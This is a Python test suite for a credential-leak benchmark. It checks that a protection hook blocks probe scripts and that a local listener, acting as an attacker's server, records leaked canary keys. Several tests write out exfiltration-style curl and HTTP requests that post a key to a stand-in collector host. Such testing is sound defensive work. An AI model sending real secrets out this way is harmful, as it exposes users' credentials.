"""leakbench's script set, the listener behind it, and what the tool's own log may hold."""
import base64
import dataclasses
import http.client
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

import _isolation  # noqa: F401
from leakbench import harness, loader, profiles, report, runner, sandbox
from stuntkey import broker, recipes, scrub


def ids(results, status):
    return {r.probe_id for r in results if r.status == status}


class TheScriptSet(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.probes = {p.id: p for p in loader.load_scripts()[0]}
        cls.none = harness.run_scripts("none")
        cls.hook = harness.run_scripts("stuntkey-hook")

    def test_the_core_set_is_untouched(self):
        self.assertEqual(len(loader.load()), 64)
        self.assertEqual(len(loader.load_benign()), 20)
        self.assertFalse({p.id for p in loader.load(extended=True)} & set(self.probes))

    def test_without_protection_every_probe_that_runs_leaks(self):
        attacks = [r for r in self.none[0] if r.status != "n/a"]
        self.assertTrue(attacks)
        self.assertEqual({r.status for r in attacks}, {"leaked"})

    # what each probe needs; everything else is Python, which is here
    NEEDS = {"npm-script-sends-key": ("npm", "curl"), "script-node-prints-environment": ("node",),
             "script-in-another-language": ("perl", "curl"), "script-python-runs-curl": ("curl",)}

    def runs_here(self, probe_id):
        need = self.NEEDS.get(probe_id, ("curl",) if "curl" in probe_id or "shell" in probe_id or "unnamed" in probe_id
                              or "builds" in probe_id else ())
        return bool(runner._bash()) and all(shutil.which(t) for t in (*need, "python"))

    def test_every_probe_that_can_run_here_does(self):
        """A probe that stops working must not hide behind "n/a"."""
        for r in self.none[0]:
            if r.probe_id.startswith("own-log"):
                self.assertEqual(r.status, "n/a", r)            # no protection, no log
            elif self.runs_here(r.probe_id):
                with self.subTest(r.probe_id):
                    printed = "print" in r.probe_id or "cats" in r.probe_id
                    self.assertEqual((r.status, r.route), ("leaked", "printed" if printed else "sent"), r)

    def test_the_hook_blocks_all_but_the_named_gaps(self):
        for r in self.hook[0]:
            if r.probe_id.startswith("own-log"):
                continue
            with self.subTest(r.probe_id):
                if self.probes[r.probe_id].known_gap:
                    self.assertIn(r.status, ("leaked",) if self.runs_here(r.probe_id) else ("leaked", "n/a"), r)
                else:
                    self.assertEqual(r.status, "blocked", r)
                    self.assertTrue(r.detail.endswith((" would", "example")) or "would" in r.detail, r)

    def test_harmless_scripts_run(self):
        for half in (self.none[1], self.hook[1]):
            self.assertFalse(ids(half, "over-blocked") | ids(half, "over-masked"))

    def test_the_log_was_really_searched(self):
        own = [r for r in self.hook[0] if r.probe_id.startswith("own-log")]
        self.assertEqual({r.probe_id: r.status for r in own}, {
            "own-log-after-broker-calls": "clean", "own-log-after-masked-output": "clean",
            "own-log-after-refused-calls": "n/a"})              # a refused command is not logged at all
        for r in own:
            if r.status == "clean":
                self.assertIn("audit.log", r.detail)

    def test_a_key_in_the_log_is_found(self):
        profile = profiles.get("stuntkey-hook")
        sbx = sandbox.with_sink(sandbox.build())
        try:
            log = os.path.join(sbx.home, "log.txt")
            profile.own_files = lambda _s: [log]
            probe = self.probes["own-log-after-refused-calls"]
            self.assertEqual(runner.run_probe(probe, sbx, profile, "x").status, "n/a")   # no log: not "clean"
            old = "path /v1/" + sbx.canary + "\n"
            with open(log, "w", encoding="utf-8") as f:
                f.write(old)
            # there before the probe began: says nothing about it, for or against
            self.assertEqual(runner.run_probe(probe, sbx, profile, "x").status, "n/a")
            asked = []

            def files(_s):
                if asked:                        # the second look: the tool has written since
                    with open(log, "a", encoding="utf-8") as f:
                        f.write(old)
                asked.append(1)
                return [log]
            profile.own_files = files
            got = runner.run_probe(probe, sbx, profile, "x")
            self.assertEqual((got.status, got.route), ("leaked", "logged"))
        finally:
            sbx.sink.close()
            sandbox.destroy(sbx)

    def test_the_report_names_what_did_not_run(self):
        text = report.script_table(*self.none, "none")
        self.assertIn("NOT RUN HERE", text)
        self.assertIn("own-log-after-refused-calls", text)
        self.assertIn("sent to a server", text)
        rows = [runner.Result("a-probe", "c", "none", "n/a", "tool missing"), runner.Result("b", "c", "none", "leaked", "")]
        self.assertIn("NOT RUN HERE (n/a, 1): a-probe", report.to_table(rows, "none"))
        self.assertEqual(json.loads(report.to_json(rows, "none", None, self.none))["not_run"], ["a-probe"])


class TheBrokersLog(unittest.TestCase):
    """A key that is not the one of the called service, in the path of a call."""

    def logged(self, path, environ=None):
        with tempfile.TemporaryDirectory() as home, \
                mock.patch.dict(os.environ, environ or {}):
            log = broker.AuditLog(os.path.join(home, "audit.log"))
            broker._log(log, {"service": "openai"}, {"OPENAI_API_KEY": "sk-not-the-one-0000"}, "GET",
                        "api.openai.com", path, 0, 0, "refused: test")
            with open(log.path, encoding="utf-8") as f:
                return f.read()

    def test_a_key_from_the_environment(self):
        key = "qz" + "7Kd9fLm2XwPt4" * 2
        text = self.logged(f"/v1/{key}", {"MY_SERVICE_TOKEN": key})
        self.assertNotIn(key, text)
        self.assertIn("/v1/", text)

    def test_a_key_in_a_known_format_in_any_spelling(self):
        key = "ghp_" + "aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5"
        for path in (f"/u/{key}", "/" + "x" * 190 + "/" + key, f"/u/%67hp_{key[4:]}"):
            text = self.logged(path)
            self.assertNotIn(key[4:20], text, path)

    def test_a_stored_key(self):
        key = "zq" + "8Hd3gLn5YvRt6" * 2
        prints = {"none": 1}
        with mock.patch.object(scrub, "load_fingerprints", return_value=prints) as loaded, \
                mock.patch.object(scrub, "mask_secrets", side_effect=lambda t, p: (t.replace(key, "***"), 1)) as mask:
            text = self.logged("/" + "x" * 195 + key)
        self.assertTrue(loaded.called)
        self.assertIs(mask.call_args.args[1], prints)
        self.assertIn(key, mask.call_args.args[0])       # looked at whole, before it is cut to length
        self.assertNotIn(key[:4], text)

    def test_an_ordinary_path_is_kept(self):
        self.assertIn("/v1/models/gpt-4o", self.logged("/v1/models/gpt-4o"))


class AnotherToolsHook(unittest.TestCase):
    def test_it_gets_the_same_environment(self):
        with tempfile.TemporaryDirectory() as d:
            out = os.path.join(d, "seen.json")
            script = os.path.join(d, "h.py")
            with open(script, "w", encoding="utf-8") as f:
                f.write("import json, os, sys\nsys.stdin.read()\n"
                        f"json.dump(dict(os.environ), open({out!r}, 'w', encoding='utf-8'))\n")
            sbx = sandbox.with_sink(sandbox.build())
            try:
                with mock.patch.dict(os.environ, {profiles.HOOK_CMD_VAR: f'"{sys.executable}" "{script}"'}):
                    profile = profiles.get("hook-cmd")
                profile.prepare(sbx)
                profile({"tool_name": "Bash", "tool_input": {"command": "ls"}, "hook_event_name": "PreToolUse"})
                with open(out, encoding="utf-8") as f:
                    seen = json.load(f)
            finally:
                sbx.sink.close()
                sandbox.destroy(sbx)
        self.assertEqual(seen["OPENAI_API_KEY"], sbx.canary)
        self.assertIn(".leakbench-keychain", seen["STUNTKEY_KEYCHAIN"])


class TheListener(unittest.TestCase):
    def test_requests_for_any_name_arrive_and_nothing_goes_out(self):
        if not shutil.which("curl"):
            self.skipTest("no curl")
        sbx = sandbox.with_sink(sandbox.build())
        try:
            self.assertEqual({v for k, v in sbx.env.items() if k.lower() in ("http_proxy", "https_proxy", "all_proxy")},
                             {sbx.sink.proxy_url})
            subprocess.run(["curl", "-s", "-m", "5", "-d", "k=" + sbx.canary, "http://collect.leakbench.example/x"],
                           env=sbx.env, capture_output=True, check=True)
            subprocess.run(["curl", "-s", "-m", "5", "https://collect.leakbench.example/y"], env=sbx.env, capture_output=True)
            got = sbx.sink.text()
            self.assertIn(sbx.canary, got)
            self.assertIn("CONNECT collect.leakbench.example:443", got)
            self.assertNotIn(sbx.canary, sbx.sink.text())
        finally:
            sbx.sink.close()
            sandbox.destroy(sbx)


class OnlyThisRunsRequests(unittest.TestCase):
    def setUp(self):
        self.sink = sandbox.Sink()
        self.addCleanup(self.sink.close)

    def ask(self, headers, url="http://collect.leakbench.example/x", method="POST", sink=None):
        conn = http.client.HTTPConnection("127.0.0.1", (sink or self.sink).port, timeout=5)
        self.addCleanup(conn.close)
        conn.putrequest(method, url, skip_host=True)
        for name, value in headers:
            conn.putheader(name, value)
        conn.putheader("Content-Length", "7")
        conn.endheaders(b"planted")
        return conn.getresponse().status

    def auth(self, sink=None):
        user = (sink or self.sink).proxy_url.split("//")[1].split("@")[0]
        return ("Proxy-Authorization", "Basic " + base64.b64encode(user.encode()).decode())

    HOST = ("Host", "collect.leakbench.example")

    def test_with_the_token_and_the_probes_host_it_is_kept(self):
        self.assertEqual(self.ask([self.HOST, self.auth()]), 200)
        self.assertEqual(self.ask([("Host", "API.OpenAI.com:80"), self.auth()], "http://api.openai.com/v1"), 200)
        self.assertIn("planted", self.sink.text())
        self.assertEqual(self.sink.refused(), 0)

    def test_missing_wrong_or_stale_token(self):
        old = sandbox.Sink()
        self.addCleanup(old.close)
        self.assertNotEqual(old.proxy_url.split("@")[0], self.sink.proxy_url.split("@")[0])
        for headers in ([self.HOST], [self.HOST, ("Proxy-Authorization", "Basic bm9wZQ==")],
                        [self.HOST, self.auth(old)]):
            self.assertEqual(self.ask(headers), 407)
        self.assertEqual(self.ask([("Host", "collect.leakbench.example:443")], "collect.leakbench.example:443",
                                  "CONNECT"), 407)
        self.assertNotIn("planted", self.sink.text())
        self.assertNotIn("CONNECT", self.sink.text())
        self.assertEqual((self.sink.refused(), self.sink.refused()), (4, 0))

    def test_a_host_no_probe_uses(self):
        ours = "http://collect.leakbench.example/x"
        for headers, url in (([("Host", "evil.invalid")], "http://evil.invalid/x"),
                             ([("Host", "evil.invalid")], ours),
                             ([("Host", "127.0.0.1")], "/x"),
                             ([("Host", "api.openai.com")], ours),          # not the one asked for
                             ([], ours),
                             ([self.HOST, self.HOST], ours),
                             ([("Host", "[")], ours)):
            self.assertEqual(self.ask(headers + [self.auth()], url), 403, (headers, url))
        self.assertNotIn("planted", self.sink.text())

    def test_a_request_from_a_web_page_is_refused(self):
        # a page in a browser sends Origin on a POST and on most requests to another site; a probe never does
        page = ("Origin", "http://evil.invalid")
        for origin in ("http://evil.invalid", "null", ""):
            self.assertEqual(self.ask([self.HOST, self.auth(), ("Origin", origin)]), 403, origin)
        self.assertEqual(self.ask([self.HOST, page]), 403)          # not 407: no password is asked for
        self.assertEqual(self.ask([("Host", "collect.leakbench.example:443"), self.auth(), page],
                                  "collect.leakbench.example:443", "CONNECT"), 403)
        self.assertNotIn("planted", self.sink.text())
        self.assertEqual(self.sink.refused(), 5)

    def test_origin_null_and_an_empty_origin_are_refused_and_not_kept(self):
        # a sandboxed iframe or a data: page sends "Origin: null": it counts as any other Origin
        for origin in ("null", ""):
            self.assertEqual(self.ask([self.HOST, self.auth(), ("Origin", origin)]), 403, repr(origin))
            self.assertEqual(self.sink.requests(), [], repr(origin))
        self.assertEqual(self.sink.refused(), 2)
        self.assertIn("null", sandbox.Sink.__doc__)

    def test_a_plain_get_from_a_page_is_refused_by_its_fetch_metadata(self):
        # an <img> or a no-cors fetch sends no Origin, but a browser adds Sec-Fetch-Site to it
        for site in ("cross-site", "same-site", "same-origin", "none", ""):
            self.assertEqual(self.ask([self.HOST, self.auth(), ("Sec-Fetch-Site", site)], method="GET"), 403, site)
            self.assertEqual(self.ask([self.HOST, ("Sec-Fetch-Site", site), ("Sec-Fetch-Mode", "no-cors")],
                                      method="GET"), 403, site)            # not 407: no password asked for
        self.assertEqual(self.ask([("Host", "collect.leakbench.example:443"), self.auth(),
                                   ("Sec-Fetch-Site", "cross-site")], "collect.leakbench.example:443", "CONNECT"), 403)
        self.assertNotIn("planted", self.sink.text())
        self.assertEqual(self.sink.refused(), 11)                           # counted as refused, like Origin
        self.assertEqual(self.ask([self.HOST, self.auth()], method="GET"), 200)   # a probe's GET is still taken

    def test_the_passwords_are_compared_as_digests_of_one_length(self):
        calls = []
        real = sandbox.secrets.compare_digest

        def compare(a, b):
            calls.append((len(a), len(b)))
            return real(a, b)
        with mock.patch.object(sandbox.secrets, "compare_digest", compare):
            for headers in ([self.HOST, self.auth()], [self.HOST, ("Proxy-Authorization", "Basic x")],
                            [self.HOST, ("Proxy-Authorization", "Basic " + "y" * 500)], [self.HOST]):
                self.ask(headers)
        self.assertEqual(calls, [(32, 32)] * 4)
        self.assertEqual(self.sink.refused(), 3)

    @unittest.skipUnless(shutil.which("node"), "node is not installed here, so its fetch is not checked")
    def test_a_real_node_fetch_is_not_taken_for_a_web_page(self):
        # Node 22's fetch sends sec-fetch-mode, but no Sec-Fetch-Site and no Origin. If a later Node
        # sent either, the listener would refuse a real leak from a Node program as a web page's
        # (403, before it asks for the password: 407), and that probe would read n/a: this fails then.
        # (Node itself reports "fetch failed": by the fetch rules a 407 answer to a program with no
        # window is a network error. What counts is why the listener refused it.)
        js = ("fetch(process.argv[1], {method: 'POST', body: 'planted'})"
              ".then(r => console.log(r.status)).catch(e => console.log('error ' + e.message))")
        # a plain environment: this computer's own proxy settings or NODE_OPTIONS must not decide it
        env = {k: v for k, v in os.environ.items() if k.upper() in ("PATH", "SYSTEMROOT", "TEMP", "TMP", "WINDIR")}
        env["HOME"] = tempfile.gettempdir()
        done = subprocess.run(["node", "-e", js, f"http://127.0.0.1:{self.sink.port}/x"], env=env,
                              capture_output=True, text=True, timeout=60)
        self.assertTrue(done.stdout.strip(), done.stderr[:300])                 # node ran
        self.assertEqual(self.sink.turned_away, [407],
                         "Node's fetch now looks like a web page to the listener (it sends Origin or "
                         "Sec-Fetch-Site), so a real leak from a Node program would score n/a: look at the "
                         "rule in leakbench/sandbox.py")

    def test_it_listens_on_this_computer_only(self):
        self.assertEqual(self.sink.server.server_address[0], "127.0.0.1")
        self.assertTrue(self.sink.proxy_url.endswith(f"@127.0.0.1:{self.sink.port}"))

    def test_a_plain_form_post_is_still_taken(self):
        # the listener plays the attacker's server: a form post (what `curl -d` sends) must count as sent
        form = ("Content-Type", "application/x-www-form-urlencoded")
        self.assertEqual(self.ask([self.HOST, self.auth(), form]), 200)
        self.assertIn("planted", self.sink.text())
        self.assertEqual(self.sink.refused(), 0)

    def test_https_with_no_host_line(self):
        # http.client in Python 3.10 and 3.11 sends CONNECT without one
        self.assertEqual(self.ask([self.auth()], "api.openai.com:443", "CONNECT"), 403)
        self.assertIn("CONNECT api.openai.com:443", self.sink.text())

    def test_every_host_in_the_probes_is_on_the_list(self):
        folder = os.path.join(os.path.dirname(sandbox.__file__), "probes", "scripts")
        hosts = set()
        for name in os.listdir(folder):
            with open(os.path.join(folder, name), encoding="utf-8") as f:
                hosts |= set(re.findall(r"https?://([A-Za-z0-9][A-Za-z0-9.-]*)", f.read()))
        self.assertEqual(hosts - {"127.0.0.1"}, set(sandbox.PROBE_HOSTS))

    def test_python_and_curl_send_the_token_by_themselves(self):
        sbx = sandbox.with_sink(sandbox.build())
        try:
            post = ("import urllib.request\nurllib.request.urlopen("
                    "'http://collect.leakbench.example/p', data=b'from-python', timeout=5)")
            subprocess.run([sys.executable, "-c", post], env=sbx.env, check=True, timeout=60)
            self.assertIn("from-python", sbx.sink.text())
            if shutil.which("curl"):
                subprocess.run(["curl", "-s", "-m", "5", "-d", "from-curl", "http://collect.leakbench.example/c"],
                               env=sbx.env, check=True, capture_output=True)
                self.assertIn("from-curl", sbx.sink.text())
            self.assertEqual(sbx.sink.refused(), 0)
        finally:
            sbx.sink.close()
            sandbox.destroy(sbx)

    def test_a_refused_send_is_not_scored_as_no_leak(self):
        probe = next(p for p in harness.load_scripts()[0] if p.check == "sent")
        sbx = sandbox.with_sink(sandbox.build())
        try:
            def send_without_token(_run, box):
                self.ask([self.HOST], sink=box.sink)
                return True, "done", ""
            with mock.patch.object(runner, "_execute", send_without_token):
                got = runner.run_probe(probe, sbx, profiles.get("none"), "none")
            self.assertEqual(got.status, "n/a")
            self.assertIn("refused", got.detail)
        finally:
            sbx.sink.close()
            sandbox.destroy(sbx)


class WhatArrived(unittest.TestCase):
    """For a sent probe: which part of a request carried the key, a placeholder that is not
    the key, and nothing at all."""

    def setUp(self):
        self.probe = next(p for p in harness.load_scripts()[0] if p.check == "sent")
        self.sbx = sandbox.with_sink(sandbox.build())
        self.addCleanup(sandbox.destroy, self.sbx)
        self.addCleanup(self.sbx.sink.close)

    def send(self, path="/x", headers=(), body=b""):
        sink = self.sbx.sink
        user = sink.proxy_url.split("//")[1].split("@")[0]
        conn = http.client.HTTPConnection("127.0.0.1", sink.port, timeout=5)
        try:
            conn.putrequest("POST", "http://collect.leakbench.example" + path, skip_host=True)
            conn.putheader("Host", "collect.leakbench.example")
            conn.putheader("Proxy-Authorization", "Basic " + base64.b64encode(user.encode()).decode())
            for name, value in headers:
                conn.putheader(name, value)
            conn.putheader("Content-Length", str(len(body)))
            conn.endheaders(body)
            self.assertEqual(conn.getresponse().status, 200)
        finally:
            conn.close()

    def run_with(self, sends, probe=None):
        def execute(_run, _box):
            for kw in sends:
                self.send(**kw)
            return True, "done", ""
        with mock.patch.object(runner, "_execute", execute):
            return runner.run_probe(probe or self.probe, self.sbx, profiles.get("none"), "none")

    def test_the_part_that_carried_the_key_is_named(self):
        c = self.sbx.canary
        for sends, parts in (([{"path": "/x?k=" + c}], ["the address (query string)"]),
                             ([{"path": "/u/" + c}], ["the address (path)"]),
                             ([{"headers": [("Authorization", "Bearer " + c)]}], ["the Authorization header"]),
                             ([{"body": ("k=" + c).encode()}], ["the body"]),
                             ([{"body": c[::-1].encode()}], ["the body"]),                   # a disguise too
                             ([{"path": "/x?a=" + c, "headers": [("X-Key", c)]}, {"body": c.encode()}],
                              ["the address (query string)", "the X-Key header", "the body"])):
            got = self.run_with(sends)
            self.assertEqual((got.status, got.route), ("leaked", "sent"), parts)
            self.assertEqual(list(got.carried_in), parts)
            self.assertIn("canary arrived at the test listener, in " + ", ".join(parts), got.detail)
            row = json.loads(json.dumps(report.script_json([got], [])))["results"][0]
            self.assertEqual(row["carried_in"], parts)

    def test_only_a_placeholder_is_never_a_leak(self):
        placeholder = "sk_ph_openai_" + "Ab3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1x"
        got = self.run_with([{"headers": [("Authorization", "Bearer " + placeholder)]}])
        self.assertNotEqual(got.status, "leaked")
        self.assertEqual(got.status, "n/a")                                   # as before: nothing leaked here
        self.assertIn("only a stuntkey placeholder (sk_ph_...) reached the listener, in the Authorization "
                      "header; not the key", got.detail)
        self.assertEqual(got.carried_in, ())

    def test_nothing_reached_the_listener(self):
        got = self.run_with([])
        self.assertEqual((got.status, got.detail), ("n/a", "nothing reached the listener"))
        real = dataclasses.replace(self.probe, run={"kind": "sh", "cmd": "curl -d x https://api.openai.com/v1/x"})
        got = self.run_with([], real)
        self.assertEqual(got.status, "n/a")
        self.assertIn("nothing reached the listener (a program that ignores the proxy settings may have sent "
                      "it to the real host, api.openai.com)", got.detail)

    def test_a_request_without_the_key(self):
        got = self.run_with([{"body": b"hello"}])
        self.assertEqual((got.status, got.detail), ("n/a", "a request reached the listener, without the key"))


class TheActivityLog(unittest.TestCase):
    """Found by the own-log probes on 2026-12-22: the log hid the key of the service being
    called, but not another stored key that the agent put into the path."""

    def test_another_stored_key_in_the_path_is_not_logged(self):
        home = tempfile.mkdtemp(prefix="sklog")
        self.addCleanup(shutil.rmtree, home, True)
        env = {"HOME": home, "USERPROFILE": home, "STUNTKEY_KEYCHAIN": "file:" + os.path.join(home, "kc")}
        second = "lb77aa0912bbcdef99aa12cd34ef5678"
        with mock.patch.dict(os.environ, env):
            scrub.remember_key("other/OTHER_KEY", second)
            log = broker.AuditLog(os.path.join(home, "log", "audit.log"))
            recipe = recipes.load_recipes(recipes.RECIPES_DIR)["openai"]
            for path in (f"/v1/models/{second}", "/v1/" + "y" * 185 + f"/{second}", "/v1/ghp_" + "aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5"):
                with self.assertRaises(broker.BrokerError):
                    broker.call(recipe, {"OPENAI_API_KEY": "sk-first-0000000000"}, "DELETE", path, audit=log,
                                policy=broker.Policy(approve=lambda _t: False))
            with open(log.path, encoding="utf-8") as f:
                text = f.read()
        self.assertEqual(text.count('"denied"'), 3)
        self.assertNotIn(second[:12], text)
        self.assertNotIn("aB3dE5fG7hJ9", text)
        self.assertIn("/v1/models/", text)


if __name__ == "__main__":
    unittest.main()
